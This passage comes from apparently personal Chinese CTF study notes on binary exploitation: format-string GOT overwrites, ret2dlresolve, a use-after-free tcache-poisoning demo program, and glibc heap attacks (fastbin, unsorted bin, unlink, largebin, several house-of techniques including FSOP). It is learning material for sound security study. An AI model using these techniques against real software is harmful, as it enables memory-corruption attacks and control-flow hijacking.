= 0x12345678
```

![image-20260719110140358](/pwn-notes/images/notes/image-20260719110140358.png)

### 5.修改got表

```python
payload=fmtstr_payload(offset, {printfGOT:systemAddress})
r.sendline(payload)
```

offset相对于格式化字符串的偏移

后面就相当于，将printf的got表改成system函数



（算了，先学到这吧）（那个非栈上的什么指针链，smff,zgln我去了，真的有点不太懂啊，就只知道是将got表分块写到栈上，然后再接着写入，修改printfGot表）





## ELF文件

![image-20260716200102780](/pwn-notes/images/notes/image-20260716200102780.png)

![image-20260716201327296](/pwn-notes/images/notes/image-20260716201327296.png)

![image-20260716201524666](/pwn-notes/images/notes/image-20260716201524666.png)



## 整数溢出

- 无符号上溢：无符号数0xFFFFFFFF加1变为0的情况。
- 无符号下溢：无符号数0减去1变为0xFFFFFFFF的情况。
- 有符号上溢：有符号数正数0x7FFFFFFF加1变为负数0x80000000，即十进制-2147483648的情况。
- 有符号下溢：有符号负数0x80000000减去1变为正数0x7FFFFFFF的情况。

1. 溢出，只有有符号数才会发生溢出。有符号数的最高位表示符号，在两正或两负相加时，有可能改变符号位的值，产生溢出。`溢出标志OF`可检测有符号数的溢出；
2. 回绕，无符号数0减1时会变成最大的数，如1字节的无符号数会变为255，而255加1会变成最小数0。`进位标志CF`可检测无符号数的回绕；

根据其各自的特性来决定的，

3.截断：

![image-20260722094230638](/pwn-notes/images/notes/image-20260722094230638.png)

加法截断，如果放到64位里面就会显现出完整的数，但是如果是32位就会截取低32位，只剩0.

















## DL

[ret2dlresolve超详细教程(x86&x64)-CSDN博客](https://blog.csdn.net/qq_51868336/article/details/114644569)

这啥

[[新手向\]ret2dl-resolve详解 - 知乎](https://zhuanlan.zhihu.com/p/37572651)

基础概念

PLT = Procedure Linkage Table，过程链接表

plt [0]（plt0）：全局唯一，公共跳板入口

```
push [ebx+4]    # push link_map* l (参数1)
jmp _dl_runtime_resolve
```





reloc_arg：偏移量

是目标重定位结构体地址距离rel.plt起始地址的距离



.rel.plt = Relocation for PLT，用于 PLT 延迟绑定的重定位段

里面存的是数组，而每一个数组都是一个Elf32_Rel 结构体



rel = l->l_reloc + reloc_arg

l->l_reloc 是结构体里的一个成员：



```c
Elf32_Rel *l_reloc;
```

**指针**，保存 **`.rel.plt` 段的起始虚拟地址**。





重定位结构体：

```c
struct Elf32_Rel {
    Elf32_Addr r_offset; // 要填充的GOT地址
    Elf32_Word r_info;
};
```

r_info:



高24位：符号下标 num 

低 8位：重定位类型 type

```c
num = r_info >> 8;    // 向右移动8位，直接丢掉最低8位type，取出高24位num
type = r_info & 0xff; // 和0xff按位与，保留最低8位，获取重定位类型
```













sym = l->l_symtab + num*16(找到需要的符号结构体)

l->l_symtab  → .dynsym  起始地址，Elf32_Sym数组首地址



Elf32_Sym 符号结构体：

```c
struct Elf32_Sym {
    Elf32_Word    st_name;   // 4字节
    Elf32_Addr    st_value;  // 4字节
    Elf32_Word    st_size;    // 4字节
    unsigned char st_info;    // 1字节
    unsigned char st_other;   // 1字节
    Elf32_Half    st_shndx;   // 2字节
};
// 总大小 = 16字节（0x10）
```

我们需要的是符号结构体中的st_name

l->l_strtab  → .dynstr  起始地址，字符串表首地址



```c
char *func_name = l->l_strtab + st_name;
```



这样就找到了函数名地址，之后就去寻找这个函数真实地址返回到一开始的重定位结构体中的offset就是一开始伪造的got表中，这样之后调用这个函数不再进行解析，直接去这个got表中获得函数地址，而这个函数地址已经被我们修改为system函数地址









## 堆

[CTF pwn 中最通俗易懂的堆入坑指南-安全KER - 安全资讯平台](https://www.anquanke.com/post/id/163971#:~:text=首先先明确一下堆的概念，堆不同于栈，堆是动态分配的（由操作系统内核或者堆管理器），只有在程序中需要时才会分配。 在 CTF 的 pwn,程序中，栈是程序加载进内存后就会出现，而堆是由 malloc、alloc、realloc 函数分配内存后才会出现。 先看看堆在虚拟内存中的位置 堆的生长方向是从低地址向高地址生长的，而栈是从高地址向低地址生长的。)

#### 堆的内存结构

运行过程中被malloc分配的内存为一个chunk，这块内存在ptmalloc中用malloc_chunk结构体表示

```c
struct malloc_chunk {

  INTERNAL_SIZE_T      prev_size;  /* Size of previous chunk (if free).  */
  INTERNAL_SIZE_T      size;       /* Size in bytes, including overhead. */

  struct malloc_chunk* fd;         /* double links -- used only if free. */
  struct malloc_chunk* bk;

  /* Only used for large blocks: pointer to next larger size.  */
  struct malloc_chunk* fd_nextsize; /* double links -- used only if free. */
  struct malloc_chunk* bk_nextsize;
};

```



堆块的不同状态：

正在使用时

![image-20260728152239012](/pwn-notes/images/notes/image-20260728152239012.png)

mem：malloc() 返回给程序的指针（用户可用区域起始）

prev_size：只有前一个 chunk 空闲的时候，这个字段才有效；前一块正在使用，此字段无意义。

P bit（最低位，Prev_inuse）
P=1：前相邻 chunk 正在被占用
P=0：前相邻 chunk 空闲，free 时会触发向前合并
M bit：mmap 分配标记（大块直接 mmap 出来的堆块才置 1，不进入任何 bin）
A bit：非主 arena 标记（子线程 arena 置 1）







被free时

![image-20260728152315412](/pwn-notes/images/notes/image-20260728152315412.png)

堆被释放之后存在了bins里

![image-20260728160524639](/pwn-notes/images/notes/image-20260728160524639.png)

先分配给fastbins然后再在smallbins然后在largbins寻找，最后去unsortedbins其它的现在还不清楚。

![image-20260728161502026](/pwn-notes/images/notes/image-20260728161502026.png)

![image-20260728161547343](/pwn-notes/images/notes/image-20260728161547343.png)

![image-20260728161616506](/pwn-notes/images/notes/image-20260728161616506.png)

[[原创\]how2heap深入浅出学习堆利用-Pwn-看雪安全社区｜专业技术交流与安全研究论坛](https://bbs.kanxue.com/thread-272416-1.htm)



### UAF

```c
#include <stdio.h>
#include <stdlib.h>

int main(void)
{
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);

    char *p = malloc(0x20);
    printf("p = %p\n", p);

    // 填充测试数据
    *(long long*)(p + 0x00) = 0x1111111111111111;
    *(long long*)(p + 0x08) = 0x2222222222222222;

    printf("-----free(p)\n");
    free(p);

    // ========= UAF 漏洞 =========
    printf("UAF read p: %s\n", p);

    // ✅正确：UAF写，直接修改tcache fd（fd就在p起始位置）
    *(long long *)p = 0xdeadbeef;

    // 第一次malloc：取出当前tcache里的0x4052a0，entry更新为我们伪造的fd=0xdeadbeef
    char *a = malloc(0x20);
    printf("a = %p\n", a);

    // 第二次malloc：返回伪造地址0xdeadbeef，拿到fake指针（AAW）
    char *fake = malloc(0x20);
    printf("fake ptr = %p\n", fake);

    getchar(); // 暂停，pwndbg调试用
    return 0;
}
```

来一步一步调一下

```c
  char *p = malloc(0x20);
```

这个就是申请堆空间，然后给p返回了一个地址

![image-20260808105457634](/pwn-notes/images/notes/image-20260808105457634.png)

没有执行之前

执行完之后

![image-20260808105545821](/pwn-notes/images/notes/image-20260808105545821.png)

当然看不懂了，来瞅瞅豆沙

首先就是0x290就是glibc自己申请的管理结构，里面有一些释放的堆块记录

![image-20260808110645569](/pwn-notes/images/notes/image-20260808110645569.png)

![image-20260808110707989](/pwn-notes/images/notes/image-20260808110707989.png)

然后下面那个，大小为0x30的就是我们申请的。

但是我们申请的是0x20，这是因为还包括了头部0x10字节，就是

![image-20260808110949840](/pwn-notes/images/notes/image-20260808110949840.png)

剩下的top_chunk就是等着被malloc的空间

![image-20260808111309282](/pwn-notes/images/notes/image-20260808111309282.png)

```powershell
pwndbg> p p
$2 = 0x4052a0
```

这个就是申请堆块返回的数据块开头的指针。

![image-20260808112100305](/pwn-notes/images/notes/image-20260808112100305.png)

此时已经向内存块写入数据

接着就该释放

![image-20260808113025575](/pwn-notes/images/notes/image-20260808113025575.png)

![image-20260808113144706](/pwn-notes/images/notes/image-20260808113144706.png)

![image-20260808113200822](/pwn-notes/images/notes/image-20260808113200822.png)

发现在free之后我们之前申请的堆块出现了一个指针，名字也变成了free chunk，同时里面的数据也改变了

![image-20260808113508822](/pwn-notes/images/notes/image-20260808113508822.png)

![image-20260808113806926](/pwn-notes/images/notes/image-20260808113806926.png)

现在来看看tache

![image-20260808113200822](/pwn-notes/images/notes/image-20260808113200822.png)

![image-20260808143936540](/pwn-notes/images/notes/image-20260808143936540.png)

![image-20260808143952606](/pwn-notes/images/notes/image-20260808143952606.png)

也就是说，一开始会告诉你tcache的准确位置，之后是空闲块的数量，接着是各个空闲链表表头。

在这里指针并没有清零，虽然里面现在存储的是tache的指针，但是可以修改里面的内容。

![image-20260808145103762](/pwn-notes/images/notes/image-20260808145103762.png)

而这个时候我们如果再次申请同样大小的堆块，那么就会从tache里面找到，0x4052a0=a

这个时候，a和p都指向这块内存

char *a = malloc(0x20);申请完之后：

![image-20260808145601427](/pwn-notes/images/notes/image-20260808145601427.png)

![image-20260808145634238](/pwn-notes/images/notes/image-20260808145634238.png)

之前的堆块被分配给了a，然后a和p都指向这块内存，

然后又申请了一次，

![image-20260808151941812](/pwn-notes/images/notes/image-20260808151941812.png)

还没懂这有什么用，只知道可以修改tcache/fd指针。

![image-20260808152522384](/pwn-notes/images/notes/image-20260808152522384.png)

也就是修改的是申请堆块的前16字节。

entries 是 tcache 登记本上的"链表头指针

或许就是一开始修改成了目标地址，之后第二次malloc的时候就会得到这个指针，这个指针可能是got表，或者其它的，这个时候我们就可以去修改里面的内容，修改为system函数地址之类的。





### double free

看的这道题居然不是有关uaf的而是doublefree的。那就来看看

我刚才浅浅的看了一眼，就是释放两次内存块，之后就开始循环了，接着修改其fd,之后再次申请，既可以得到目标地址。

![image-20260808155100040](/pwn-notes/images/notes/image-20260808155100040.png)

这个写的挺好

## GLIBC2.23

![image-20260907152500907](/pwn-notes/images/notes/image-20260907152500907.png)

### fastbin attack:

来来来，先瞅瞅这都是啥。

首先是chunk结构

![image-20260907155212679](/pwn-notes/images/notes/image-20260907155212679.png)

![image-20260911162106494](/pwn-notes/images/notes/image-20260911162106494.png)

然后就是根据fastbin特性，然后就是释放堆块使之进入fastbin之后修改指针，编辑其中的指针指向后门函数什么的

，所以前提条件就是存在uaf等，能够修改指针。

![image-20260908181557774](/pwn-notes/images/notes/image-20260908181557774.png)

之后再次获取两次相同大小的chunk就可以。

unsoortedbin attack

介绍一下unsoetedbin:

┌──────────────────────────────────────────────────┐
│  Unsorted Bin = 释放后暂时存放的"中转站"          │
│                                                  │
│  特点:                                           │
│  1. 所有 size > 0x80 的 chunk 释放后先进这里      │
│  2. 下次 malloc 时会遍历，按大小分到 small/large  │
│  3. 双向链表 (有 fd 和 bk)                        │
│  4. FIFO 顺序                                    │
│  5. 只有一个链表，不按大小分                       │
└──────────────────────────────────────────────────┘

与fastbin对比：

![image-20260908182137790](/pwn-notes/images/notes/image-20260908182137790.png)

### unsortedbin

![image-20260908182957715](/pwn-notes/images/notes/image-20260908182957715.png)

![image-20260908183609761](/pwn-notes/images/notes/image-20260908183609761.png)

也就是释放一个大小满足unsortedbin的堆块，之后利用相关的漏洞之后就可以修改指针，然后就可以取出来接着就能够去获取后门函数，或者是泄露fd指针，因为指向的是main_area和libc有关，这样就可以泄露libc。

fastbin和unsortedbin释放后区别;

```
使用中:                           free 后:
┌──────────────────┐              ┌──────────────────┐
│  prev_size       │              │  prev_size       │
│  size = 0x41     │              │  size = 0x41     │
│  data0: AAAA     │              │  fd = next_chunk │  ← 只覆盖前 8 字节！
│  data1: BBBB     │              │  data1: BBBB     │  ← 不变！
│  data2: CCCC     │              │  data2: CCCC     │  ← 不变！
└──────────────────┘              └──────────────────┘

Fastbin 是单链表，只需要 fd (8字节)
→ 只覆盖数据区前 8 字节
→ data1 之后不变

使用中:                           free 后:
┌──────────────────┐              ┌──────────────────┐
│  prev_size       │              │  prev_size       │
│  size = 0x111    │              │  size = 0x111    │
│  data0: AAAA     │              │  fd = arena+0x68 │  ← 覆盖前 8 字节
│  data1: BBBB     │              │  bk = arena+0x68 │  ← 覆盖后 8 字节
│  data2: CCCC     │              │  data2: CCCC     │  ← 不变！
└──────────────────┘              └──────────────────┘

Unsorted Bin 是双向链表，需要 fd + bk (16字节)
→ 覆盖数据区前 16 字节
→ data2 之后不变
```

![image-20260921192820322](/pwn-notes/images/notes/image-20260921192820322.png)

恢复之后

![image-20260921192908954](/pwn-notes/images/notes/image-20260921192908954.png)

就是尾部删除，头部插入

![image-20260921192956179](/pwn-notes/images/notes/image-20260921192956179.png)



#### Unlink

```
已知: *(&arr[0]) = P    (arr[0] 处存着 P 的地址)

我们要让:
*(FD + 0x18) == P    → FD + 0x18 = &arr[0]    → FD = &arr[0] - 0x18
*(BK + 0x10) == P    → BK + 0x10 = &arr[0]    → BK = &arr[0] - 0x10

设:
FD = &arr[0] - 0x18
BK = &arr[0] - 0x10

验证:
*(FD + 0x18) = *(&arr[0] - 0x18 + 0x18) = *(&arr[0]) = P ✅
*(BK + 0x10) = *(&arr[0] - 0x10 + 0x10) = *(&arr[0]) = P ✅

检查通过！
```

检查通过之后，执行写入。

```
FD = &arr[0] - 0x18
BK = &arr[0] - 0x10

写入 1: FD->bk = BK
即: *(FD + 0x18) = BK
即: *(&arr[0]) = &arr[0] - 0x10
即: arr[0] = &arr[0] - 0x10    ← ⭐ arr[0] 变了！

写入 2: BK->fd = FD
即: *(BK + 0x10) = FD
即: *(&arr[0]) = &arr[0] - 0x18
即: arr[0] = &arr[0] - 0x18    ← ⭐ 又写了一次！
```

所以使得arr[0]存储的值发生了变化

largebin attack 

与普通释放的的chunk的区别，就是还多加了两个指针，虽然现在还不知道能干啥。

首先就是大小不同，大小是大于0x400。

![image-20260909182716534](/pwn-notes/images/notes/image-20260909182716534.png)





### largebin attack

![image-20260925090501719](/pwn-notes/images/notes/image-20260925090501719.png)

![image-20260925093423176](/pwn-notes/images/notes/image-20260925093423176.png)

[[原创\]Largebin attack总结-二进制漏洞-看雪安全社区｜专业技术交流与安全研究论坛](https://bbs.kanxue.com/thread-262424-1.htm)

好好看（简略看过，还需细看）

#### 第二次：

largebin 插入过程

![image-20261020152423105](/pwn-notes/images/notes/image-20261020152423105.png)



取出过程：

![image-20261020152721386](/pwn-notes/images/notes/image-20261020152721386.png)

这个看懂了，就是修改其largebin中的堆块的bk_nextsize（因为取出的时候是按照bk_nextsize来取得）,指向那个我们需要的地址，因为那个堆还未释放，所以我们可以修改其相应的值，绕过相应的检查，但是（什么是和smallbin一样unlink机制是啥，现在不太清楚）

![image-20261020153643944](/pwn-notes/images/notes/image-20261020153643944.png)

查看largebin运行原理：

![image-20261020183317059](/pwn-notes/images/notes/image-20261020183317059.png)

申请三个堆块，

![image-20261020183419817](/pwn-notes/images/notes/image-20261020183419817.png)

![image-20261020184520380](/pwn-notes/images/notes/image-20261020184520380.png)

释放此时第一个堆块进入unsortedbin![image-20261020184644479](/pwn-notes/images/notes/image-20261020184644479.png)

加上隔离块之后：

![image-20261020185648382](/pwn-notes/images/notes/image-20261020185648382.png)

就算一开始被释放也是会先进入unsortedbin.

![image-20261020185905641](/pwn-notes/images/notes/image-20261020185905641.png)

接下来会进行整理，就会进入largebin

![image-20261020190233294](/pwn-notes/images/notes/image-20261020190233294.png)

又申请一个

![image-20261020190439781](/pwn-notes/images/notes/image-20261020190439781.png)

这都是啥啊，看不懂。

直接deepseek再次

![image-20261020200402906](/pwn-notes/images/notes/image-20261020200402906.png)

![image-20261020200455373](/pwn-notes/images/notes/image-20261020200455373.png)

![image-20261020200531329](/pwn-notes/images/notes/image-20261020200531329.png)

我去，这个看着正常多了

![image-20261020200637985](/pwn-notes/images/notes/image-20261020200637985.png)

依旧仍然释放四个堆块

![image-20261020200752525](/pwn-notes/images/notes/image-20261020200752525.png)

还是依旧进入unsortedbin

![image-20261020201142612](/pwn-notes/images/notes/image-20261020201142612.png)

因为申请的是0x20大小的，所以第一个0x400大小的就会被分割，分了0x20之后就又会被放在unsoretdbin，之后那些大的就会被放进largebin

![image-20261020202018078](/pwn-notes/images/notes/image-20261020202018078.png)

确实也是双向链表结构啊，

接下来取了一个大小是0x3f0也就是0x400大小的，这里是直接将0x604420给取走了

，同时这里unsortedbin里面这时还是会进行整理，就是会被放入smallbin

![image-20261020202518484](/pwn-notes/images/notes/image-20261020202518484.png)

![image-20261020202451029](/pwn-notes/images/notes/image-20261020202451029.png)

![image-20261020203353418](/pwn-notes/images/notes/image-20261020203353418.png)

接下来又申请一个0x400就是0x410,正好是850又会被取走

![image-20261020202910060](/pwn-notes/images/notes/image-20261020202910060.png)

![image-20261020202924513](/pwn-notes/images/notes/image-20261020202924513.png)

接下来请求的是0x400但是此时链表中就只是剩下了0x420大小的，会被分割

![image-20261020204038141](/pwn-notes/images/notes/image-20261020204038141.png)

![image-20261020204120994](/pwn-notes/images/notes/image-20261020204120994.png)

![image-20261020210220092](/pwn-notes/images/notes/image-20261020210220092.png)

大小是0x31

之后应该还是会被分到smallbin，感觉smallbin就只是存放那些先在unsortedbin中之后被切割的。























### house of  force

###  

通过堆溢出 / UAF 篡改 top chunk 的 `size` 字段为极大值，欺骗分配器认为堆顶有近乎无限的空闲空间；先申请一块计算好大小的内存，把 top 指针精准移动到**目标地址往前 0x10** 的位置，下一次申请内存时，malloc 就会从目标地址处分配并返回，最终实现让 malloc 返回任意指定的可写内存地址。

```c
      victim = av->top;//获取当前top chunk的地址
      size = chunksize (victim);//计算top chunk的大小

      if ((unsigned long) (size) >= (unsigned long) (nb + MINSIZE))
      //MINSIZE就是堆块的最小size，32位程序为0x10，64位程序为0x20
      //如果top chunk的大小大于nb(程序执行malloc需要分配的内存大小)
      //加上MINSIZE的大小，就从top chunk中来切一块内存
      //之所以要加上MINSIZE是要保证切割后剩余的内存要是一个完整的堆块
        {
          remainder_size = size - nb;//remainder_size为切割后的剩余大小
          remainder = chunk_at_offset (victim, nb);//remainder为切割前top chunk+nb的值，也就是切割后top chunk的地址
          av->top = remainder;//更新top chunk
          //下面两个set_head给切割出去的堆块以及切割后的top chunk设置新的size
          set_head (victim, nb | PREV_INUSE |
                    (av != &main_arena ? NON_MAIN_ARENA : 0));
          set_head (remainder, remainder_size | PREV_INUSE);

          check_malloced_chunk (av, victim, nb);//调试用的，这里没用
          void *p = chunk2mem (victim);//返回用户指针
          alloc_perturb (p, bytes);
          return p;
        }

```

remainder_size = size - nb

remainder = chunk_at_offset (victim, nb)

![image-20261023174746497](/pwn-notes/images/notes/image-20261023174746497.png)

![image-20261023175148105](/pwn-notes/images/notes/image-20261023175148105.png)

此时在已经知道nb的情况下，再次根据相关机制那么就可以得到相关的remainder地址

![image-20261023175647625](/pwn-notes/images/notes/image-20261023175647625.png)

```
request_size=target_addr-0x20-victim
```

也就是说只需要request_size=targeet_addr-0x20-top_chunk

同时还需要满足条件，通过size检查，修改top_chunk的size位为-1,转化成无符号数就会变成极大的数值





















### house of einherjar

利用 off-by-one（1 字节溢出），把后面 chunk 的 PREV_INUSE 置 0，并且伪造 prev_size。free 的时候，glibc 会错误向前合并，跳过中间正在使用的 chunk，把很远的一个空闲 chunk 和当前 chunk 合并在一起，最终造出 chunk overlap（堆重叠）。

![image-20260925165434749](/pwn-notes/images/notes/image-20260925165434749.png)

```shell
1. 填满 B 的数据区，溢出写 C 的 `prev_size`，改成 `0x200`（A.size+B.size = 0x100+0x100）
2. 溢出再写 1 字节，把 C.size 的最低位从 1 → 0，C.size 变成 `0x100`
> 
> 现在 glibc 看到 C：PREV_INUSE=0，认为**前面有一个空闲 chunk**，空闲 chunk 大小是 prev_size=0x200
3. `free(C)`
   - glibc：前一个 chunk 空闲，向前合并！
   - 计算前 chunk 地址：`C_addr - prev_size = 0x602200 - 0x200 = 0x602000` → 正好是 Chunk A！
   - unlink Chunk A，合并 A + C，中间的 B 被包进大空闲块里面。
4. 结果：
> 
> Chunk B 的指针仍然可用读写，但 B 所在内存已经属于空闲 unsorted bin 块。**堆重叠达成！**
```

### house of lore(需补充)

漏洞本质：bk 被无条件信任，唯一约束是 bck->fd == victim。攻击者只要能同时控制"链尾的 bk"和"目标处的 fd"，就能把任意地址塞进 smallbin 链表。

但是调完之后发现其实在一开始的堆中需要改变其bk之外还需要在你伪造的堆块之后一般是两个堆块，之后就是在里面伪造相关指针了

通过条件：

```c
victim = last(bin);                              // 取链尾
bck = victim->bk;                                // ★ 完全信任 bk
if (bck->fd != victim) error("...corrupted");    // 唯一的检查
bin->bk = bck;                                   // bck 成为新链尾
bck->fd = bin;
```

触发条件：

一开始申请大堆块之后释放的时候进入的是unsoretdbin

但是之后，再次申请大堆块也就是，不属于unsoretdbin中的话，就会被放进smallbin中。

这个时候如果有堆溢出，修改其smallbin中的bk指针就可指向伪造的堆块就可以。

然后就是伪造的两个堆块相互配合就可以

通过就可以了

然后调的那个是栈上的，所以之后栈溢出修改返回地址就可以。

### House of Einherjar 

额，看着好像 就只是修改堆块的pre_size大小和innuse位















### house of storm

关注两个地方：unsorted bin和large bin

豆包一开始讲的啥啊

[House Of Storm-先知社区](https://xz.aliyun.com/news/12119)

第二次：

MINSIZE:

当你调用 `malloc(1)` 或 `malloc(0x10)` 这类小请求时，glibc 实际返回给你的 chunk 大小就是 `MINSIZE`（32 字节）。其中，一部分空间用于存储 chunk 的元数据（如 `size` 字段），剩下的才是用户数据区。

`MINSIZE` 在分配逻辑中也是一个重要的判断阈值。例如，当从一个大空闲块（如 top chunk）中分割出所需内存后，**剩余的部分必须不小于 `MINSIZE`**，才有保留为一个独立空闲块的价值，否则整个大块都会被直接分配出去。



malloc_consolidate:

1. **`free()` 时达到阈值**：这是最常见的触发方式。当一个被释放的 chunk 大小超过 `FASTBIN_CONSOLIDATION_THRESHOLD`（默认 **64KB**）时，为了避免 fastbin 过度膨胀，`free` 会调用 `malloc_consolidate` 来清理所有的 fastbin。
2. **`malloc()` 处理大请求前**：当程序请求一个**大块内存**（`large request`）时，`malloc` 可能会先调用 `malloc_consolidate`，期望通过合并 fastbin 中的碎片，能凑出一个满足大请求的空闲块，从而避免向系统申请新的内存（`sbrk` 或 `mmap`）。
3. **分配器初始化时**：`malloc_consolidate` 有时也负责在首次调用 `malloc` 时完成分配器的初始化工作。



`__builtin_expect(EXP, N)`，意思是**“我期望表达式 `EXP` 的值等于 `N`**

`av->system_mem` 是这个 arena **从系统（`sbrk`/`mmap`）申请到的总堆内存量**，记录在 `malloc_state` 里

`av->last_remainder` 是 arena（`malloc_state`）里的指针，记录【上一次分割 small 块之后剩下的那个 unsorted bin chunk】

![image-20261021202354789](/pwn-notes/images/notes/image-20261021202354789.png)

![image-20261021202719014](/pwn-notes/images/notes/image-20261021202719014.png)



request2size:

它是 glibc 里的宏，把你传给 malloc 的「用户想要的字节数 (req)」，换算成 ptmalloc 内部用的 chunk 总大小（nb）

![image-20261021203152520](/pwn-notes/images/notes/image-20261021203152520.png)

![image-20261021203327613](/pwn-notes/images/notes/image-20261021203327613.png)



```
chunk_at_offset(victim, nb)
```

![image-20261021203730662](/pwn-notes/images/notes/image-20261021203730662.png)



```c
#define set_head(p, s)   ((p)->size = (s))
```

![image-20261021205800532](/pwn-notes/images/notes/image-20261021205800532.png)



```c
#define chunk2mem(p)   ((void*)((char*)(p) + 2*SIZE_SZ))
```

![image-20261021210422251](/pwn-notes/images/notes/image-20261021210422251.png)



所以说就是这个漏洞发生在chunk从unsortedbin进入largebin的时候

那代码实在有点绕，关键是长。所以简明要点























### house of orange

目前就是先修改top chunk的相关参数之后经过unsortedbin attack 然后是

向指定的内存空间写入（）

fsop还没看

overflow函数调用：参数是结构体第一个的首地址，也就是第一个参数

int (*__overflow)(FILE *fp, int ch);

![image-20260928164112360](/pwn-notes/images/notes/image-20260928164112360.png)

简单总结：

题目中没有free，但是存在堆溢出，这个时候我们可以利用相关的malloc机制来控制相关的堆块进入我们想让他们进入的bin中。

首先是topchunk进入unsortedbin，为什么需要topchunk?

![image-20260928171607588](/pwn-notes/images/notes/image-20260928171607588.png)

修改条件：

![image-20260928171912261](/pwn-notes/images/notes/image-20260928171912261.png)

![image-20260928173414990](/pwn-notes/images/notes/image-20260928173414990.png)

没看懂这段payload

反正就只是知道这段改的是相应的old_top_chunk的相关字节

之后这个topchunk就进入unsoretdbin中了，（当然看wp时候看到还是需要泄露堆地址和libc地址，这时就需要largebinattack了，largebin的size字段泄露对地址，而unsortedbin中的fd和bk字段泄露的即是mian_area也就是libc地址）

接下来就是unsoretdbinattack 就是修改unsorted bin 的bk指针为io_list_all-0X10地址，接下来io_list_all里面就会被写入main_area+88的地址

![image-20260928174518533](/pwn-notes/images/notes/image-20260928174518533.png)

当然这里写入的因该是io_list_all-0x10;

所以下一次再申请堆块的时候，io_list_all就会被写入main_area+88

而我们需要改动的是其结构体里面的chain(main_area+168)这个chain其实决定了下一个io_list_all结构体的地址，让这个地址又是smallbin中size为0x60的数组，所以我们就可以再来一个smallbin来更改结构体里面的内容。

![image-20260928174936848](/pwn-notes/images/notes/image-20260928174936848.png)

需要根据绕过的检查来更改内容：

io_over_flow的触发条件：

![image-20260928175511630](/pwn-notes/images/notes/image-20260928175511630.png)

mode=0,_IO_write_ptr=1,_IO_write_base=0

而这个函数的第一个fp就是，这个结构体中的第一个内容，就是flags.

而我们能修改的其实是第2个结构体，我们需要这个mode<0 overflow才不会触发，这个时候才会根据chain找到下一个结构体，进而触发相关的操作。

house of orange中的函数调用流程为：

__libc_malloc->malloc_printerr->libc_message->abort->_IO_flush_all_lockp

前面也说了，控制第2个结构体是通过smallbin改写的（这就需要上一个结构体中的chain地址为堆块地址）然后调用函数的时候是根据vtable表，这个里面

```c#
const struct _IO_jump_t _IO_wstrn_jumps attribute_hidden =
{
  JUMP_INIT_DUMMY,
  JUMP_INIT(finish, _IO_wstr_finish),
  JUMP_INIT(overflow, (_IO_overflow_t) _IO_wstrn_overflow),
  JUMP_INIT(underflow, (_IO_underflow_t) _IO_wstr_underflow),
  JUMP_INIT(uflow, (_IO_underflow_t) _IO_wdefault_uflow),
  JUMP_INIT(pbackfail, (_IO_pbackfail_t) _IO_wstr_pbackfail),
  JUMP_INIT(xsputn, _IO_wdefault_xsputn),
  JUMP_INIT(xsgetn, _IO_wdefault_xsgetn),
  JUMP_INIT(seekoff, _IO_wstr_seekoff),
  JUMP_INIT(seekpos, _IO_default_seekpos),
  JUMP_INIT(setbuf, _IO_default_setbuf),
  JUMP_INIT(sync, _IO_default_sync),
  JUMP_INIT(doallocate, _IO_wdefault_doallocate),
  JUMP_INIT(read, _IO_default_read),
  JUMP_INIT(write, _IO_default_write),
  JUMP_INIT(seek, _IO_default_seek),
  JUMP_INIT(close, _IO_default_close),
  JUMP_INIT(stat, _IO_default_stat),
  JUMP_INIT(showmanyc, _IO_default_showmanyc),
  JUMP_INIT(imbue, _IO_default_imbue)
};


```

所以最终调用也就是说需要满足的是函数触发条件，第一个结构体中的mode为正，这样才能进入第二个，然后smallbin堆溢出修改第二个结构体中的先关参数，再伪造我们创建的假的vtable表，里面放入我们构造的system函数，之后flag再填入我们需要的参数，最后触发。

[关于house of orange(unsorted bin attack &&FSOP)的学习总结 - ZikH26 - 博客园](https://www.cnblogs.com/ZIKH26/articles/16712469.html)

<!-- sync-hash: 25293694dd1fb95d452e4eaec6259de3884260211a9a5b3d21873378b5e86b54 -->
